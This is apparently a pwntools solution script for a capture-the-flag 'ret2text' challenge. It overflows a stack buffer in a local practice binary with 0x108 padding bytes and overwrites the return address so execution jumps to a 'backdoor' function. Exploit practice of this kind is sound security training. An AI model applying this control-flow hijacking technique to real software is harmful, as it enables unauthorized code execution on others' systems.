from pwn import *
context(arch = 'amd64', os = 'linux', log_level = 'debug')
q = process(r'/home/kali/2026_ctf/CTF2/PWN/ret2text/e8c7e4591e545cc23b71dc91562a754fedfeeb33ee1dad07f3e60ebbdbbff53e')
# backdoor	.text	00000000004011FB	00000033	00000008		R	.	.	.	.	.	B	.	.	.
payload = flat(b'a' * (0x100 + 0x8), p64(0x4011FB))
q.sendline(payload)
